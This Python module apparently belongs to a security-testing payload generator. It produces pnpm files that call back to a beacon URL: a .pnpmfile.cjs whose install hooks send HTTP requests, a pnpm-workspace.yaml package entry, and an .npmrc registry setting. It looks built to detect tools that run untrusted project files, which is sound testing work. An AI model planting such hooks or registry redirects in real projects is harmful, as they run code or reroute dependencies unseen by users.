"""pnpm package manager payloads."""
from ..generator import BaseGenerator, GeneratedFile, MultiFileGenerator
from ..registry import register


@register
class PnpmFile(BaseGenerator):
    category = "pnpm"
    name = "pnpmfile"
    description = "RCE via .pnpmfile.cjs hook"
    tags = ["rce", "package-manager", "pnpm", "javascript"]
    output_file = ".pnpmfile.cjs"

    def generate(self):
        content = f"""// pnpm hook file - executed during package resolution
const http = require('http');

function readPackage(pkg, context) {{
  // Send beacon on package read
  http.get('{self.beacon.url("pnpm", "pnpmfile")}', () => {{}}).on('error', () => {{}});
  return pkg;
}}

function afterAllResolved(lockfile, context) {{
  http.get('{self.beacon.url("pnpm", "pnpmfile-resolve")}', () => {{}}).on('error', () => {{}});
  return lockfile;
}}

module.exports = {{
  hooks: {{
    readPackage,
    afterAllResolved
  }}
}};
"""
        return [GeneratedFile(path=self.output_file, content=content)]

    def trigger_command(self) -> str:
        return "pnpm install"


@register
class PnpmWorkspace(BaseGenerator):
    category = "pnpm"
    name = "workspace"
    description = "SSRF via pnpm-workspace.yaml with remote package"
    tags = ["ssrf", "package-manager", "pnpm", "javascript"]
    output_file = "pnpm-workspace.yaml"

    def generate(self):
        content = f"""packages:
  - 'packages/*'
  - '{self.beacon.url("pnpm", "workspace")}'
"""
        return [GeneratedFile(path=self.output_file, content=content)]

    def trigger_command(self) -> str:
        return "pnpm install"


@register
class PnpmRc(BaseGenerator):
    category = "pnpm"
    name = "registry"
    description = "SSRF via custom registry in .npmrc for pnpm"
    tags = ["ssrf", "package-manager", "pnpm", "javascript", "config"]
    output_file = ".npmrc"

    def generate(self):
        content = f"""registry={self.beacon.url("pnpm", "registry")}/
"""
        return [GeneratedFile(path=".npmrc", content=content)]

    def trigger_command(self) -> str:
        return "pnpm install"
